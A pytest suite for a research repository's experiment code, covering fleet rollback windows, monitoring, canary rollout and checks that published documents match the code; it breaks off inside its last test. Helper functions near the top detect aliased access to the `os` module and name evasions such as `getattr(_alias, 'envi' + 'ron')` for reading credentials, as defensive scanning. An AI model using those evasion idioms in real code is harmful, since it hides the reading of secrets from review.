"""One test per row the measurement layer publishes.

The suite next door covers the library the experiments call. Nothing covered
the experiments themselves, and the two are not the same surface: a library
can be correct while the code that measures it reports a constant. The
published table is the product, so the table is what these tests hold.

They share the rule the audit tests share, applied one layer up. A measurement
run in a state where two quantities agree cannot tell them apart, so each test
here names the state in which the row it pins has content: a fleet where the
gated paths and the reaching paths are different sets, a rebuild where the
retained rows and the regenerated rows would diverge, a pair of rates whose
subsets are different sizes.

The runs are deliberately small. A test that reproduces the published figure
is a slow copy of `scripts/run_all.py`; what is worth pinning is that the code
computes the row rather than asserts it.
"""
import ast
import builtins
import contextlib
import hashlib
import inspect
import io
import itertools
import json
import os
import pathlib
import re
import runpy
import signal
import struct
import sys
import tokenize

import pytest

import conftest
from experiments import common
from trainer import model as trainer_model
from experiments import m1_rollback as m1
from experiments import m2_monitoring as m2
from experiments import m3_lineage as m3
from experiments import m4_reproducibility as m4
from experiments import m5_governance as m5
from experiments import m6_canary as m6
from experiments import m7_regions as m7
from fleet.robot import WINDOW, Fleet
from monitor.detector import RateMonitor
from registry import lineage
from registry.audit import AuditLog
from registry.audit import _hash as audit_hash


def _reaches_os(node, os_names=("os",)):
    """Could this expression be the `os` module, however it was bound?

    The binding, not the spelling. `node.id == "os"` is true of `os.environ`
    and false of `import os as _o; _o.environ`, which is the same capability
    wearing a different name. The capability scan resolves bindings for the
    modules on the reproduction path; this walk covers the whole tree,
    including the gate scripts, so it takes the resolved names.

    The default keeps the bare spelling for a caller that has not resolved
    the file's imports.
    """
    # `sys.modules[<anything>]` may be os whatever key it is given.
    return ((isinstance(node, ast.Name) and node.id in os_names)
            or (isinstance(node, ast.Attribute) and node.attr in os_names)
            or (isinstance(node, ast.Subscript)
                and isinstance(node.value, ast.Attribute)
                and node.value.attr == "modules"))


#: The modules whose namespace holds the process environment: os, and the
#: platform module os re-exports it from.
_OS_MODULES = ("os", "posix", "nt")


def _os_bindings(tree):
    """Every name in this module that can reach the `os` module.

    An import is not the only way to bind a module: `import os as _o` and
    `import os` followed by `_alias = os` both bind it, so
    `getattr(_alias, "envi" + "ron")` reads a credential through either.

    Resolved to a FIXPOINT, because `_a = os; _b = _a` is two hops and one
    pass would stop after the first. The routes covered:
        import os / import os as _o / import os.path as _p
        from posixpath import os    -- os taken out of another module
        _a = os                     -- plain assignment, and chains of them
        _a = _b = os                -- multiple targets
        __import__("os")            -- and importlib.import_module("os")
        importlib.import_module(<computed>)  -- REFUSED, because a module name
            this walk cannot read may be "os", and the safe direction here is
            to treat it as though it were.
    """
    names = set(_OS_MODULES)
    while True:
        before = len(names)
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for alias in node.names:
                    root = alias.name.split(".")[0]
                    if root in _OS_MODULES:
                        names.add(alias.asname or root)
            elif isinstance(node, ast.ImportFrom):
                for alias in node.names:
                    if alias.name in _OS_MODULES:
                        names.add(alias.asname or alias.name)
            elif isinstance(node, ast.Assign):
                # Tuple unpack first, because `_a, _b = os, sys` is an Assign
                # whose target and value are both Tuples, so neither branch
                # below fires and `_a` would never enter the set.
                targets = node.targets
                if (len(targets) == 1
                        and isinstance(targets[0], (ast.Tuple, ast.List))
                        and isinstance(node.value, (ast.Tuple, ast.List))
                        and len(targets[0].elts) == len(node.value.elts)):
                    for target, item in zip(targets[0].elts, node.value.elts):
                        if (isinstance(target, ast.Name)
                                and isinstance(item, ast.Name)
                                and item.id in names):
                            names.add(target.id)
                    continue
                value, binds = node.value, False
                if isinstance(value, ast.Name) and value.id in names:
                    binds = True
                elif isinstance(value, ast.Call) and (
                        _is_named(value.func, "import_module")
                        or _is_named(value.func, "__import__")):
                    if not value.args:
                        binds = False
                    elif isinstance(value.args[0], ast.Constant):
                        binds = value.args[0].value in _OS_MODULES
                    else:
                        binds = True
                if binds:
                    for target in node.targets:
                        if isinstance(target, ast.Name):
                            names.add(target.id)
        if len(names) == before:
            return names


def _is_named(func, wanted):
    """Is this call to `wanted`, however the caller reached it?"""
    return ((isinstance(func, ast.Name) and func.id == wanted)
            or (isinstance(func, ast.Attribute) and func.attr == wanted))


def _load_script(name):
    """Load scripts/<name>.py as a module.

    scripts/ is not a package and is not on sys.path, and the tests that
    exercise a checker have each loaded one by path since the first of them.
    This is that idiom, written once.
    """
    import importlib.util
    path = (pathlib.Path(__file__).resolve().parent.parent
            / "scripts" / (name + ".py"))
    spec = importlib.util.spec_from_file_location("script_" + name, path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod

from registry.store import GateRefusal, Registry


# --- fixtures, because these runs cost seconds and every test wants one --
@pytest.fixture(scope="module")
def m5_result():
    return m5.run()


@pytest.fixture(scope="module")
def m3_result():
    return m3.run()


@pytest.fixture(scope="module")
def m1_grid():
    """The severity grid. Cheap once the models are built."""
    return m1.severity_sweep()


@pytest.fixture(scope="module")
def m1_small():
    """The smallest fleet M1 sweeps. The window parts are the same code."""
    return m1.run(n_robots=2)


def _reg(version="v1"):
    reg = Registry(AuditLog())
    reg.models[version] = {"weights": [[0.0] * 5] * 3, "lineage": {}}
    reg.approvals[version] = "test"
    reg.desired = version
    return reg


# --- the baseline the monitor is fitted on ------------------------------
def test_the_baseline_uses_only_windows_the_whole_fleet_contributed_to():
    """Robots join at their own poll phase, so the early windows are partial.

    A partial window is wider than the steady state, the threshold is the mean
    minus k standard deviations, and a wider baseline is a looser alert. The
    claim has content only on a fleet whose first windows are in fact partial,
    so this asserts that they are before asserting they were excluded.
    """
    n = 8
    reg = _reg("v1")
    fleet = Fleet(n, poll_every=120)
    mon = RateMonitor(k_sigma=3.0)
    want = RateMonitor().min_baseline
    fitted = common.fit_on_full_windows(
        fleet, mon, n, want, lambda: fleet.tick(reg, lambda v: [[0.0] * 5] * 3))
    assert fitted is not None and len(fitted) == want
    partial = [w for w in fleet.telemetry if w["frames"] < n * WINDOW]
    assert partial, "no partial window existed, so nothing was excluded"
    assert all(w["frames"] == n * WINDOW for w in fitted)
    assert all(w not in partial for w in fitted)


def test_the_baseline_gives_up_rather_than_fitting_on_a_short_run():
    """Returning early with fewer windows would fit on whatever it had."""
    n = 4
    reg = _reg("v1")
    fleet = Fleet(n, poll_every=120)
    mon = RateMonitor(k_sigma=3.0)
    calls = [0]

    def tick():
        calls[0] += 1
        if calls[0] <= 200:
            fleet.tick(reg, lambda v: [[0.0] * 5] * 3)

    assert common.fit_on_full_windows(fleet, mon, n, 500, tick) is None


# --- M1. the window, and the sweep beside it ----------------------------
def test_m1_the_window_parts_account_for_the_whole_window(m1_small):
    w = m1_small["window_clock_frames"]
    assert w["detect"] + w["decide"] + w["converge"] == w["total"]
    assert w["decide"] == m1.DECIDE_FRAMES
    assert w["detect"] != w["converge"], "the parts must differ to be told apart"


def test_m1_the_ratio_is_detect_over_converge_and_not_the_other_way_up(m1_small):
    """Taken on a fleet where the two differ, so an inversion is visible."""
    # The checker's own function is called, and its arithmetic is not retyped here.
    # check_readme_numbers.py only runs as a standalone script, so a copy of
    # its formula here would leave a swapped division order in the checker
    # invisible to pytest. Calling it makes a change to the checker visible.
    from scripts import check_readme_numbers as deriver
    w = m1_small["window_clock_frames"]
    assert m1_small["detect_over_converge_ratio"] == deriver.detect_over_converge(w)
    flipped = {"detect": w["converge"], "converge": w["detect"]}
    assert m1_small["detect_over_converge_ratio"] != deriver.detect_over_converge(
        flipped), "the ratio is the same either way up, so this pins nothing"


def test_m1_the_frames_on_the_bad_model_span_the_whole_window(m1_small):
    """The headline number counts a window, and a window has two ends.

    The near end: frames the fleet ran on the old model must not appear in
    the count. The far end: the count must keep rising after the rollback
    command, because robots go on running the bad model until they poll. A
    count that stops at the decision is the cost of deciding, and it reads
    exactly like the cost of the incident.
    """
    n = m1_small["inputs"]["n_robots"]
    w = m1_small["window_clock_frames"]
    frames = m1_small["fleet_frames_on_bad_model"]
    at_rollback = m1_small["fleet_frames_on_bad_model_before_rollback"]
    assert frames > 0, "the fleet never ran the bad model, so nothing was cost"
    assert frames < w["total"] * n, (
        "every robot ran the bad model for the whole window, which is what "
        "booking frames against the desired version would report")
    assert 0 < at_rollback < frames, (
        "the count did not move between the rollback command and convergence")


def test_m1_the_frame_count_is_taken_after_the_window_closed(m1_small):
    """A count taken mid-window drops the robots still inside it.

    `frames_on` sums completed telemetry windows, so the run ticks to a
    window boundary before counting. Taking the count one tick earlier loses
    whichever robots were still on the bad model in the open window, and the
    published total falls by a handful of frames while every inequality the
    other test asserts still holds.
    """
    counted_to = m1_small["fleet_frames_counted_to"]
    assert counted_to % WINDOW == 0, (
        "the count was taken inside an open window")
    assert counted_to >= m1_small["window_clock_frames"]["converged"], (
        "the count was taken before the last robot came off the bad model")


def test_m1_the_severity_grid_covers_both_knobs_and_disagrees_with_itself(
        m1_grid):
    """A grid whose cells all agree is a grid that did not need running.

    The claim the README draws from it is about where the direction changes,
    so the grid has to contain cells on both sides of one, at more than one
    severity and more than one fleet size. Every cell also has to say whether
    an alert fired at all, because a configuration that never detected the
    regression is not a configuration where reversion won.
    """
    assert len(m1_grid) == 12
    assert {r["corrupt_fraction"] for r in m1_grid} == {0.10, 0.20, 0.40}
    assert {r["n_robots"] for r in m1_grid} == {2, 4, 8, 16}
    # A cell that never alerted keeps its row and carries no ratio. Dropping
    # those rows would report a completer grid than was measured; giving them
    # a verdict would award a race that never ran.
    quiet = [r for r in m1_grid if not r["alerted"]]
    assert quiet, "every cell alerted, so the no-alert case is untested here"
    for r in quiet:
        assert r["ratio"] is None and r["detect_dominates"] is None
    fired = [r for r in m1_grid if r["alerted"]]
    verdicts = {r["detect_dominates"] for r in fired}
    assert verdicts == {True, False}, "the grid is constant, so it says nothing"
    for r in fired:
        assert r["detect_dominates"] == (r["detect"] > r["converge"])
    # Both knobs matter: fixing either one still leaves both verdicts around.
    at_severity = {r["detect_dominates"] for r in fired
                   if r["corrupt_fraction"] == 0.20}
    at_size = {r["detect_dominates"] for r in fired if r["n_robots"] == 16}
    assert at_severity == {True, False}, "fleet size alone changes nothing"
    assert at_size == {True, False}, "severity alone changes nothing"


def test_m1_the_sweep_reads_dominance_from_the_pair_it_measured(monkeypatch):
    """Both sides of the crossing, so a constant cannot pass for the answer."""
    canned = {2: {"detect": 100, "converge": 51},
              8: {"detect": 75, "converge": 106}}

    def fake_run(n_robots=8, poll_every=120, **kw):
        d, c = canned[n_robots]["detect"], canned[n_robots]["converge"]
        return {"window_clock_frames": {"detect": d, "converge": c},
                "detect_over_converge_ratio": round(d / c, 3),
                # The sweep carries a cost column, so the stub answers the
                # cost question too.
                "fleet_frames_on_bad_model": n_robots * poll_every,
                "inputs": {"poll_every": poll_every}}

    monkeypatch.setattr(m1, "run", fake_run)
    rows = {r["n_robots"]: r for r in m1.sweep_fleet_sizes(sizes=(2, 8))}
    assert rows[2]["detect_dominates"] is True
    assert rows[8]["detect_dominates"] is False
    assert rows[2]["ratio"] > 1 > rows[8]["ratio"]


def test_m1_full_assembles_the_headline_and_the_sweep_in_one_result(
        monkeypatch):
    """Two callers building the result separately is how one goes unchecked.

    The sweep is not decoration beside the headline; the README's verdict on
    P1 depends on it, so a `full()` that returned the headline alone would
    publish a ratio with nothing to scope it. There are two sweeps, on two
    fleet seeds, and they have to be different seeds: where the ratio crosses
    one is the sentence a reader takes away, and one seed cannot tell whether
    that crossing is a property of the fleet size or of the draw.
    """
    monkeypatch.setattr(m1, "run", lambda **kw: {
        "window_clock_frames": {"detect": 1, "converge": 2},
        "detect_over_converge_ratio": 0.5})
    monkeypatch.setattr(m1, "sweep_fleet_sizes",
                        lambda fleet_seed=900: ["swept at %d" % fleet_seed])
    # The poll sweep is assembled here too. The stubbed `run` has no frame
    # count for a real sweep to read, so the sweep is stubbed as well: each
    # member of the published result is named by the test that checks the
    # result is assembled in one place.
    monkeypatch.setattr(m1, "sweep_poll_intervals",
                        lambda **kw: ["polls swept"])
    monkeypatch.setattr(m1, "sweep_decide", lambda **kw: ["decides swept"])
    out = m1.full()
    assert out["detect_over_converge_ratio"] == 0.5
    assert out["fleet_size_sweep"] == ["swept at 900"]
    assert out["fleet_size_sweep_second_seed"] != out["fleet_size_sweep"], (
        "both sweeps came off the same fleet seed, so the second says nothing")
    assert out["poll_interval_sweep"] == ["polls swept"], (
        "full() no longer assembles the poll-interval sweep, so the README's "
        "poll table would be published by a second caller nothing checks")
    assert out["decide_sweep"] == ["decides swept"], (
        "full() no longer assembles the decide sweep")


def test_m1_reports_nothing_when_the_baseline_never_forms(monkeypatch):
    """A fleet that never fills a window has no baseline to alert against.

    It says so. A bare None from all three failure paths lets the caller
    publish every one of them as `alerted: False`. That is a reading, and the
    wrong one for this branch, where nothing ever watched.
    """
    monkeypatch.setattr(m1, "fit_on_full_windows", lambda *a, **k: None)
    assert m1.unmeasured(m1.run(n_robots=2)) == m1.NO_BASELINE
    assert m1.unmeasured(m1.full()) == m1.NO_BASELINE
    # Not a window by another name: nothing measurable came back with it.
    assert "window_clock_frames" not in m1.run(n_robots=2)


def test_m1_reports_nothing_rather_than_a_window_when_no_alert_fires(
        monkeypatch):
    """The other way a run can fail, and the one with a number attached.

    A baseline forms, the fleet runs the bad model, and the monitor never
    fires. Publishing that as a window puts the search limit into the detect
    column, where it reads as a slow detection rather than as none at all.
    The limit is lowered so the branch is reached in seconds; nothing else
    about the run changes.
    """
    monkeypatch.setattr(m1, "MAX_FRAMES", 300)
    monkeypatch.setattr(RateMonitor, "observe", lambda self, window: False)
    r = m1.run(n_robots=2)
    assert m1.unmeasured(r) == m1.NO_ALERT
    assert "window_clock_frames" not in r


@pytest.mark.parametrize("module,heading", [
    ("experiments.m1_rollback", "## M1, the rollback window"),
    ("experiments.m3_lineage", "## M3, breaking the lineage one link at a time"),
    ("experiments.m4_reproducibility", "## M4, rebuilding a model from its record"),
    ("experiments.m5_governance", "## M5, the paths that reach a robot"),
    ("experiments.m6_canary", "## M6, what a staged rollout buys"),
    ("experiments.m7_regions", "## M7, the rollback window across regions"),
])
def test_each_sample_run_experiment_block_is_that_command_s_own_output(
        module, heading, tmp_path, monkeypatch, capsys):
    """SAMPLE_RUN.md says every block is its command's own output.

    The figure deriver never opens SAMPLE_RUN.md, and no mutation entry names
    these blocks, so a published window edited to `detect 999, decide 999,
    converge 999` would pass every other gate. THE MODULE'S OWN `__main__` IS
    EXECUTED, not re-implemented here. Copying its print loop into the test
    would make this a second implementation that can drift from the first, and
    `dup-formula` exists to refuse exactly that. `RESULTS` is redirected to a
    temp directory so a test never writes into the tree it is checking, and
    the redirect keeps the `results/` prefix, because that prefix is part of
    the captured line.
    """
    published = _sample_run_block(heading)
    monkeypatch.setattr(common, "RESULTS", tmp_path / "results")
    # DROPPED FROM sys.modules FIRST. `runpy.run_module` on a module the suite
    # has already imported warns that the result "may be unpredictable", and a
    # test that provokes that warning is not evidence of anything. Removing the
    # entry makes the run a genuine first execution; monkeypatch puts it back.
    monkeypatch.delitem(sys.modules, module, raising=False)
    capsys.readouterr()
    runpy.run_module(module, run_name="__main__")
    got = capsys.readouterr().out.rstrip("\n")
    assert got == published, (
        "SAMPLE_RUN.md's %s block is not what %s prints now:\n"
        "--- published ---\n%s\n--- produced ---\n%s"
        % (heading, module, published, got))


def test_m1_prints_an_unmeasured_fleet_size_row_by_its_reason(capsys):
    """M1's printout names an unmeasured sweep row's reason.

    Both sweeps keep a row they could not measure, with no figures. The
    printout says why instead of formatting the missing figures.
    """
    from experiments import m1_rollback
    root = pathlib.Path(__file__).resolve().parent.parent
    out = json.loads((root / "results" / "m1_rollback.json").read_text())
    row = out["fleet_size_sweep"][0]
    for k in ("detect", "converge", "ratio", "detect_dominates",
              "fleet_frames_on_bad_model", "frames_per_robot_interval"):
        row[k] = None
    row["unmeasured"] = "no alert fired"
    poll = out["poll_interval_sweep"][0]
    for k in ("detect", "converge", "fleet_frames_on_bad_model",
              "frames_per_robot_interval"):
        poll[k] = None
    poll["unmeasured"] = "the fleet never converged"
    capsys.readouterr()
    m1_rollback.report(out)
    printed = capsys.readouterr().out
    assert "%2d robots  unmeasured: no alert fired" % row["n_robots"] in printed
    assert "poll interval sweep" in printed
    assert ("poll %3d  unmeasured: the fleet never converged"
            % poll["poll_every"]) in printed
    assert "None" not in printed


def test_the_sample_run_m2_block_is_what_m2_prints_for_the_published_results():
    """The SAMPLE_RUN.md M2 block is what M2 prints for the published results.

    Every two-copies shape in m1/m3/m4/m5/m6 is held at one remove by the
    capture test above; this holds M2's.

    This one does not re-run the experiment. `python3 -m
    experiments.m2_monitoring` takes minutes, because `run()` draws two
    336-trial grids plus three reseeds, four sensitivity thresholds and five
    drift levels. It is the slowest experiment by several times, so it is not
    re-run inside the suite.

    The block is rendered through the module's own code from the published
    results: `common.write` for the first line and `m2.report` for the rest.
    Neither is re-implemented here: a second copy of a print loop drifts from
    the first with nothing to notice, and `dup-formula` matches duplicated
    arithmetic, not a duplicated print loop. `write` is called with RESULTS
    redirected to a temp directory, so the line it prints is produced rather
    than quoted and no test writes into the tree it is checking.

    This leaves one fact unproved: that `results/m2_monitoring.json` is what
    `run()` computes. CI holds that by running `scripts/run_all.py` in
    rewrite mode and failing the job if `git status --porcelain` on
    `results/` prints anything; `run_all.py --check` is the same comparison by hand, and
    it names two shapes the CI form can only report as a dirty path: a
    results file the rebuild starts producing, and one it has stopped
    producing. The string `--check` is not in that workflow. That `__main__`
    calls `report` is held by
    `test_the_m2_command_still_prints_the_block_it_publishes`.
    """
    published = _sample_run_block("## M2, what the monitor catches and what "
                                 "it misses")
    root = pathlib.Path(__file__).resolve().parent.parent
    out = json.loads((root / "results" / "m2_monitoring.json").read_text())

    import io, contextlib, tempfile
    buf = io.StringIO()
    original = common.RESULTS
    try:
        common.RESULTS = pathlib.Path(tempfile.mkdtemp()) / "results"
        with contextlib.redirect_stdout(buf):
            common.write("m2_monitoring.json", out)
            m2.report(out)
    finally:
        common.RESULTS = original
    got = buf.getvalue().rstrip("\n")
    assert got == published, (
        "SAMPLE_RUN.md's M2 block is not what experiments.m2_monitoring "
        "prints for the published results:\n"
        "--- published ---\n%s\n--- produced ---\n%s" % (published, got))
    # The first line is the one `write` REALLY PRINTS. If the redirect
    # changed the path it reports, the comparison above would be pinning a
    # temp directory rather than the published block.
    assert got.splitlines()[0] == "wrote results/m2_monitoring.json", (
        "the redirected write() did not print the published path: %r"
        % (got.splitlines()[0],))


def test_the_gitleaks_block_reports_this_repositorys_own_commit_count():
    """SAMPLE_RUN's gitleaks block and the prose beside it agree on the count.

    The prose explains the gitleaks commit count, and the block shows it. The
    number is what a reader of the file is most likely to try to reconcile,
    because the document draws attention to it, so the prose is held to the
    block's count. It is not compared with git.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    capture = (root / "SAMPLE_RUN.md").read_text()
    m = re.search(r"INF (\d+) commits scanned", capture)
    assert m, "SAMPLE_RUN.md no longer shows a gitleaks commit count"
    shown = int(m.group(1))

    # The comparison is prose against block, both inside this file, and not
    # against `git rev-list` on the live checkout. Asking git here fails for
    # two separate reasons: a capture is a dated fact, so it legitimately
    # keeps saying three after a fourth commit lands, and the repository's own
    # mutation-sweep recipe runs in a scratch copy with exactly one commit,
    # where such a check cannot pass at all. The sweep's control run would
    # read the suite as already red and the sweep would refuse to start. A
    # gate that cannot pass in the checkout this repository's own documented
    # Workflow creates is not a gate.
    words = {"no": 0, "one": 1, "two": 2, "three": 3, "four": 4, "five": 5,
             "six": 6, "seven": 7, "eight": 8, "nine": 9, "ten": 10}
    claimed = []
    for m2 in re.finditer(r"(?<!\w)(\w+) commits?(?!\w)", capture):
        tok = m2.group(1).lower()
        if tok.isdigit():
            claimed.append(int(tok))
        elif tok in words:
            claimed.append(words[tok])
    wrong = [c for c in claimed if c != shown]
    assert not wrong, (
        "SAMPLE_RUN.md's gitleaks block scanned %d commit(s) and its own "
        "prose claims %r. The paragraph beside that number exists to stop a "
        "reader reconciling it; if it names a different count it is doing "
        "the opposite." % (shown, wrong))


def test_security_md_states_the_capture_time_in_central_time():
    """SECURITY.md states the capture time in US Central time.

    The document explains that bandit's stamp is UTC and can therefore name a
    later day than the run, and gives the Central time beside it. The UTC stamp
    it quotes is bandit's own, and the Central time and date are held to it,
    converted in America/Chicago whatever zone the machine running the test
    is in.
    """
    import datetime
    import zoneinfo
    root = pathlib.Path(__file__).resolve().parent.parent
    security = (root / "SECURITY.md").read_text()
    reading = json.loads(
        (root / "security" / "bandit_reading.json").read_text())
    stamped = datetime.datetime.fromisoformat(
        reading["generated_at"].replace("Z", "+00:00"))
    local = stamped.astimezone(zoneinfo.ZoneInfo("America/Chicago"))
    m = re.search(r"is (\d\d:\d\d) Central", security)
    assert m, "SECURITY.md no longer states the capture time in local terms"
    assert ("%s is %s Central on %s." % (reading["generated_at"], local.strftime("%H:%M"),
                                         local.date().isoformat())) in " ".join(security.split()), (
        "SECURITY.md does not state bandit's own stamp, %s, beside its Central time"
        % reading["generated_at"])
    assert m.group(1) == local.strftime("%H:%M"), (
        "SECURITY.md says the capture was taken at %s Central and the tool "
        "stamped %s, which is %s Central."
        % (m.group(1), reading["generated_at"], local.strftime("%H:%M")))
    # The date beside it, so a stamp that really does cross midnight is
    # never described by a stale day.
    assert local.date().isoformat() in security, (
        "SECURITY.md does not name the local date of the capture, %s"
        % local.date().isoformat())


_NUMBER_WORDS = {"one": 1, "two": 2, "three": 3, "four": 4, "five": 5,
                 "six": 6, "seven": 7, "eight": 8, "nine": 9, "ten": 10,
                 "eleven": 11, "twelve": 12,
                 "twenty": 20, "thirty": 30, "forty": 40, "fifty": 50,
                 "sixty": 60}


def _suite_time_problem(readme_minutes, recorded_minutes):
    """Why the README's suite figure does not describe the recorded run, or
    None: it must be within two minutes, or 40 percent, of it."""
    if abs(readme_minutes - recorded_minutes) <= max(2.0, 0.4 * recorded_minutes):
        return None
    return ("README says the suite takes about %d minutes; SAMPLE_RUN.md records %.1f"
            % (readme_minutes, recorded_minutes))


def test_the_ci_test_job_timeout_covers_the_work_the_readme_says_it_runs():
    """The CI test job's timeout is at least twice what its steps cost.

    The job runs the suite, the mutation sweep and the results rebuild in
    series. README.md states how long each takes; the timeout must be at least
    twice their sum, so a job that does what the README describes is not
    canceled by its own wall clock. The suite's figure is within two minutes,
    or 40 percent, of the run SAMPLE_RUN.md records.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    readme = " ".join((root / "README.md").read_text().split())
    ci = (root / ".github" / "workflows" / "ci.yml").read_text()
    phrases = {
        "suite": r"`python3 -m pytest tests/ -q` is the next step up and "
                 r"takes about (\w+) minutes",
        "sweep": r"needs a clean checkout and about (\w+) (minutes|hours)",
        "rebuild": r"reproduces all of `results/` in about (\w+) minutes",
    }
    minutes = {}
    for name, rx in phrases.items():
        m = re.search(rx, readme)
        assert m, "README no longer states how long the %s takes" % name
        assert m.group(1) in _NUMBER_WORDS, (
            "README states the %s in a figure this test cannot read: %r"
            % (name, m.group(1)))
        minutes[name] = _NUMBER_WORDS[m.group(1)] * (60 if m.group(m.lastindex) == "hours" else 1)
    run = re.search(r"^\d+ passed in ([\d.]+)s", (root / "SAMPLE_RUN.md").read_text(), re.M)
    assert run, "SAMPLE_RUN.md no longer records the suite's time"
    recorded = float(run.group(1)) / 60
    assert _suite_time_problem(minutes["suite"], recorded) is None, _suite_time_problem(
        minutes["suite"], recorded)
    assert _suite_time_problem(2, recorded) and _suite_time_problem(round(recorded) + 30, recorded)
    assert _suite_time_problem(8, 10) is None and _suite_time_problem(5, 10)
    assert _suite_time_problem(5, 3) is None and _suite_time_problem(13.5, 10) is None
    assert _suite_time_problem(5.5, 3) and _suite_time_problem(14.5, 10)
    job = re.search(r"^  test:\n(.*?)(?=^  \S)", ci, re.M | re.S)
    assert job, "ci.yml has no `test` job"
    t = re.search(r"^    timeout-minutes: (\d+)$", job.group(1), re.M)
    assert t, "ci.yml's test job declares no timeout-minutes"
    need = 2 * sum(minutes.values())
    assert int(t.group(1)) >= need, (
        "ci.yml's test job times out at %s minutes; the README prices its "
        "steps at %r, so it needs at least %d"
        % (t.group(1), minutes, need))


def test_the_m2_command_still_prints_the_block_it_publishes():
    """The M2 command prints the block it publishes.

    The capture test renders `report()` from the published results;
    `run_all.py --check` rebuilds the results from `run()`. Together they
    prove `render(run()) == block`, but neither runs `python3 -m
    experiments.m2_monitoring`, which is the thing SAMPLE_RUN's header is a
    claim about. The other six are pinned by `runpy.run_module(module,
    run_name="__main__")`. Replacing `report(out)` with `pass` keeps the
    line count, so the published-loc gate does not fire, and leaves every
    capture test green.

    This test therefore reads `__main__` itself. It asserts the three calls and their
    order, because the first line of the published block is what `write`
    prints: swapping `write` and `report` makes the block differ from what
    the command produces. It parses rather than executes, because executing
    is the cost the whole arrangement exists to avoid.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    src = (root / "experiments" / "m2_monitoring.py").read_text()
    tree = ast.parse(src)
    guard = [n for n in tree.body
             if isinstance(n, ast.If)
             and ast.unparse(n.test) == "__name__ == '__main__'"]
    assert len(guard) == 1, (
        "experiments/m2_monitoring.py no longer has exactly one "
        "`if __name__ == \"__main__\":` block")
    calls = []
    for node in guard[0].body:
        for sub in ast.walk(node):
            if isinstance(sub, ast.Call) and isinstance(sub.func, ast.Name):
                calls.append(sub.func.id)
    assert calls == ["run", "write", "report"], (
        "m2's __main__ runs %r. It must call run(), then write() -- whose "
        "line is the first line of the published block -- then report(), "
        "which prints the rest. Nothing else executes this command, so this "
        "is the only thing holding it." % (calls,))


def test_security_md_publishes_the_number_of_invariants_that_exist():
    """A deleted invariant is not silent.

    The checker prints how many claims it ran, so a run checking one fewer
    would read like a run checking them all. The count is published so that
    removing a whole entry, its predicate, its prose and its falsifiers,
    makes a DOCUMENT false, which is the only direction this repository has
    a gate for: `main()` fails a predicate whose prose has gone, never prose
    whose predicate has gone.
    """
    import importlib.util
    root = pathlib.Path(__file__).resolve().parent.parent
    spec = importlib.util.spec_from_file_location(
        "check_infra_count", root / "scripts" / "check_infra_claims.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    security = (pathlib.Path(__file__).resolve().parent.parent
                / "SECURITY.md").read_text()
    stated = re.search(r"holds (\d+) invariants", security)
    assert stated is not None, "SECURITY.md no longer states the invariant count"
    assert int(stated.group(1)) == len(mod.INVARIANTS), (
        "SECURITY.md says %s invariants and the checker defines %d"
        % (stated.group(1), len(mod.INVARIANTS)))


def _sample_run_block(heading):
    """The fenced block that follows `heading` in SAMPLE_RUN.md, without its
    `$ command` line, that line is the invocation, not the output."""
    root = pathlib.Path(__file__).resolve().parent.parent
    text = (root / "SAMPLE_RUN.md").read_text()
    after = text[text.index(heading) + len(heading):]
    body = after[after.index("```") + 3:]
    body = body[:body.index("```")].strip("\n")
    return body.split("\n", 1)[1]


def test_the_recall_to_accuracy_ratio_holds_at_every_seed_it_is_tried_at(
        monkeypatch):
    """README says recall moves several times further than accuracy at every
    dataset seed tried; this tries several.

    TRAIN_SEED and TEST_SEED are the dataset seeds the repository uses, 11 and
    12. The fleet seeds that are varied elsewhere do not reach the model,
    because `build()` is memoized on (corrupt_fraction, config) and trains on
    `scenes.dataset(TRAIN_SEED)`.

    This tries three further pairs. The assertion is the RATIO, not either
    figure: recall must move several times further than accuracy, which is
    the property the sentence is about and the reason a headline accuracy
    number is a poor instrument for this failure. The cache is cleared
    between pairs because it is keyed on the corruption and the config and
    not on the seeds it trains against.
    """
    ratios = {}
    monkeypatch.setattr(common, "_BUILT", {})
    for train_seed, test_seed in ((11, 12), (21, 22), (31, 32), (101, 102)):
        monkeypatch.setattr(common, "TRAIN_SEED", train_seed)
        monkeypatch.setattr(common, "TEST_SEED", test_seed)
        common._BUILT.clear()
        clean = common.build()[2]
        dirty = common.build(corrupt_fraction=0.40)[2]
        recall_drop = clean["person_recall"] - dirty["person_recall"]
        accuracy_drop = clean["accuracy"] - dirty["accuracy"]
        assert accuracy_drop > 0, (train_seed, test_seed, clean, dirty)
        ratios[(train_seed, test_seed)] = recall_drop / accuracy_drop
    common._BUILT.clear()
    assert all(r >= 4 for r in ratios.values()), ratios
    assert ratios[(11, 12)] >= 4, ratios
    # The seeds must actually have reached the model. Asserting only the
    # ratio at each pair is satisfied by four IDENTICAL pairs: replacing
    # `scenes.dataset(TRAIN_SEED)` with `scenes.dataset(11)` makes the
    # monkeypatch a no-op, every pair trains on the same rows, and the test
    # passes while trying one seed under a name that says four. Distinct
    # ratios are the cheapest evidence that the patch had an effect.
    assert len(set(round(r, 6) for r in ratios.values())) > 1, (
        "every seed pair produced the same ratio, so the seeds did not reach "
        "the model and this test tried one seed: %r" % (ratios,))


def test_m1_reports_nothing_rather_than_a_window_when_the_fleet_never_converges(
        monkeypatch):
    """The THIRD way a run can fail: the fleet never converges.

    Both waits in `run` end either on the thing they wait for or on
    MAX_FRAMES. A fleet that never converges publishes no window, rather than
    `converge: MAX_FRAMES`, the search bound itself, as a measured
    convergence time.

    Asserts the absence of a result, not a particular number: no window may
    be published at all, which is what the two branches above already do.
    """
    monkeypatch.setattr(m1, "MAX_FRAMES", 400)
    monkeypatch.setattr(Fleet, "converged", lambda self, version: False)
    r = m1.run(n_robots=2)
    assert m1.unmeasured(r) == m1.NO_CONVERGE
    assert "window_clock_frames" not in r
    # It is not the no-alert reason. An alert DID fire on this path, so a
    # row saying "no alert fired" would be false rather than merely coarse.
    assert m1.unmeasured(r) != m1.NO_ALERT


# --- the manifests, which no test can otherwise reach --------------------
def test_the_manifests_name_only_modules_that_exist_or_are_declared():
    """The manifests name only modules that exist or are declared.

    Nothing runs the manifests, so a command naming a module this repository
    does not contain fails nowhere. The check resolves every command against
    the tree and requires each unresolvable one to be declared, and it is
    asserted here so the mutation suite can defend it like anything else.
    """
    import importlib.util
